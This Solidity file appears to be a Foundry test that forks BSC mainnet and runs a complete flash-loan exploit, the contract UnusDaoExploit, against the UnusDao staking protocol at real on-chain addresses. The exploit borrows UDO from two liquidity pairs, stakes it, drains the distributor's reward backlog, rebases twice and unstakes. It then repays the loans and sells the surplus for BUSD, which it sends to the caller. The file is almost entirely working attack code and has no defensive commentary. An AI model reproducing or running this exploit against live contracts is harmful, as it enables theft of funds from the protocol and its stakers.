// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm2 {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function roll(uint256) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
    function txGasPrice(uint256) external;
    function envOr(string calldata, string calldata) external view returns (string memory);
}
interface IERC202 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IPair2 {
    function swap(uint256, uint256, address, bytes calldata) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}
interface IStaking2 {
    function stake(uint256, address) external returns (bool);
    function unstake(uint256, bool) external;
    function rebase() external;
}
interface IDistributor2 { function distribute() external returns (bool); }

contract UnusDaoExploit {
    address constant UDO = 0xB91Ec4F9D7D12A1aC145A7Ae3b78AFb45856C9c8;
    address constant sUDO = 0x76D91700CE49968DC314a23287343Ed9A0571eD0;
    address constant STAKING = 0xC34AF465Aac5928afec7e3642BD8Ca7873a7F2b2;
    address constant DISTRIBUTOR = 0x9788E7Cbd9Ae8138D0EEE170ecBb67B09dcb0573;
    address constant PAIR1 = 0x1f9e3432a89E53dA95AC85c76CCb129841166e69;
    address constant PAIR2 = 0x364952dC20b5720b7fd3e73141cF6A85d9af8643;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;

    uint256 public q1;
    uint256 public q2;
    uint256 public calls;
    uint256 public busdOut;
    bool private entered;

    event ExploitResult(uint256 calls_, uint256 busdOut_, uint256 udoLeft);

    function run() external returns (uint256) {
        require(!entered, "entered");
        entered = true;
        (uint112 r10,,) = IPair2(PAIR1).getReserves();
        (uint112 r20,,) = IPair2(PAIR2).getReserves();
        q1 = uint256(r10) - 1;
        q2 = uint256(r20) - 1;
        require(q1 > 1000e9 && q2 > 10e9, "low liquidity");
        IPair2(PAIR1).swap(q1, 0, address(this), hex"01");
        uint256 leftover = IERC202(UDO).balanceOf(address(this));
        require(leftover > 0, "no leftover");
        _sellOptimal(leftover);
        uint256 bal = IERC202(BUSD).balanceOf(address(this));
        busdOut = bal;
        if (bal > 0) IERC202(BUSD).transfer(msg.sender, bal);
        emit ExploitResult(calls, busdOut, IERC202(UDO).balanceOf(address(this)));
        return bal;
    }

    function BiswapCall(address, uint256 amount0Out, uint256 amount1Out, bytes calldata) external {
        require(msg.sender == PAIR1, "not pair1");
        require(amount1Out == 0, "bad out1");
        IPair2(PAIR2).swap(q2, 0, address(this), hex"02");
        _core();
        uint256 repay1 = (amount0Out * 1000 + 997) / 998;
        require(IERC202(UDO).balanceOf(address(this)) >= repay1, "cannot repay1");
        IERC202(UDO).transfer(PAIR1, repay1);
    }

    function pancakeCall(address, uint256 amount0Out, uint256 amount1Out, bytes calldata) external {
        require(msg.sender == PAIR2, "not pair2");
        require(amount1Out == 0, "bad out2");
        _core();
        uint256 repay2 = (amount0Out * 10000 + 9974) / 9975;
        require(IERC202(UDO).balanceOf(address(this)) >= repay2, "cannot repay2");
        IERC202(UDO).transfer(PAIR2, repay2);
    }

    bool private coreDone;
    function _core() internal {
        if (coreDone) return;
        coreDone = true;
        IERC202(UDO).approve(STAKING, type(uint256).max);
        IERC202(sUDO).approve(STAKING, type(uint256).max);
        uint256 amount = IERC202(UDO).balanceOf(address(this));
        require(amount > 0, "no principal");
        IStaking2(STAKING).stake(amount, address(this));
        uint256 n;
        while (IDistributor2(DISTRIBUTOR).distribute()) {
            n++;
            require(n <= 6500, "backlog too large");
        }
        calls = n;
        IStaking2(STAKING).rebase();
        IStaking2(STAKING).rebase();
        uint256 sBal = IERC202(sUDO).balanceOf(address(this));
        IStaking2(STAKING).unstake(sBal, false);
    }

    function _quote(uint256 u1, uint256 b1, uint256 u2, uint256 b2, uint256 x1, uint256 x2) internal pure returns (uint256) {
        uint256 o1 = (b1 * x1 * 998) / (u1 * 1000 + x1 * 998);
        if (o1 > 0) o1 -= 1;
        uint256 o2 = (b2 * x2 * 9975) / (u2 * 10000 + x2 * 9975);
        if (o2 > 0) o2 -= 1;
        return o1 + o2;
    }

    function _sellOptimal(uint256 L) internal {
        require(L > 0, "zero");
        (uint112 u1_, uint112 b1_,) = IPair2(PAIR1).getReserves();
        (uint112 u2_, uint112 b2_,) = IPair2(PAIR2).getReserves();
        uint256 u1 = uint256(u1_); uint256 b1 = uint256(b1_);
        uint256 u2 = uint256(u2_); uint256 b2 = uint256(b2_);
        uint256 lo = 0;
        uint256 hi = L;
        for (uint256 i = 0; i < 100; i++) {
            if (hi - lo <= 3) break;
            uint256 m1 = lo + (hi - lo) / 3;
            uint256 m2 = hi - (hi - lo) / 3;
            if (_quote(u1,b1,u2,b2,m1,L-m1) < _quote(u1,b1,u2,b2,m2,L-m2)) {
                lo = m1;
            } else {
                hi = m2;
            }
        }
        uint256 bestX = lo;
        uint256 bestV = _quote(u1,b1,u2,b2,lo,L-lo);
        uint256 vEnd = _quote(u1,b1,u2,b2,0,L);
        if (vEnd > bestV) { bestV = vEnd; bestX = 0; }
        vEnd = _quote(u1,b1,u2,b2,L,0);
        if (vEnd > bestV) { bestV = vEnd; bestX = L; }
        for (uint256 x = lo; x <= hi && x <= L; x++) {
            uint256 v = _quote(u1,b1,u2,b2,x,L-x);
            if (v > bestV) { bestV = v; bestX = x; break; }
        }
        if (bestX > 0) {
            uint256 out1 = (b1 * bestX * 998) / (u1 * 1000 + bestX * 998);
            if (out1 > 0) out1 -= 1;
            IERC202(UDO).transfer(PAIR1, bestX);
            IPair2(PAIR1).swap(0, out1, address(this), "");
        }
        if (L > bestX) {
            uint256 x2 = L - bestX;
            (uint112 u2n, uint112 b2n,) = IPair2(PAIR2).getReserves();
            uint256 out2 = (uint256(b2n) * x2 * 9975) / (uint256(u2n) * 10000 + x2 * 9975);
            if (out2 > 0) out2 -= 1;
            IERC202(UDO).transfer(PAIR2, x2);
            IPair2(PAIR2).swap(0, out2, address(this), "");
        }
    }
}

contract OptimalTest {
    Vm2 constant vm = Vm2(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant UDO = 0xB91Ec4F9D7D12A1aC145A7Ae3b78AFb45856C9c8;
    address constant PAIR1 = 0x1f9e3432a89E53dA95AC85c76CCb129841166e69;
    address constant PAIR2 = 0x364952dC20b5720b7fd3e73141cF6A85d9af8643;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    uint256 constant PIN = 142463071;
    event log_named_uint(string key, uint256 val);

    function setUp() public {
        string memory rpc = vm.envOr("BSC_FORK_RPC", "https://bsc-mainnet.public.blastapi.io");
        vm.createSelectFork(rpc, PIN);
        vm.txGasPrice(50_000_000);
        vm.roll(PIN);
    }

    function _scenario(uint256 N) internal {
        uint256 targetBlock = 140975789 + (N - 1) * 9600;
        if (targetBlock < PIN) targetBlock = PIN;
        vm.roll(targetBlock);
        uint256 g0 = gasleft();
        UnusDaoExploit e = new UnusDaoExploit();
        uint256 out = e.run();
        uint256 used = g0 - gasleft();
        emit log_named_uint("N", N);
        emit log_named_uint("block", targetBlock);
        emit log_named_uint("calls", e.calls());
        emit log_named_uint("busd_out", out);
        emit log_named_uint("udo_left", IERC202(UDO).balanceOf(address(e)));
        emit log_named_uint("gas", used);
    }


    function testMaturityThreshold() public {
        uint256 snap = vm.snapshot();
        _scenario(3185);
        vm.revertTo(snap);
        _scenario(3186);
    }

    function testOptimalScenarios() public {
        uint256 snap = vm.snapshot();
        _scenario(155);
        vm.revertTo(snap);
        _scenario(3174);
        vm.revertTo(snap);
        _scenario(5500);
    }
}
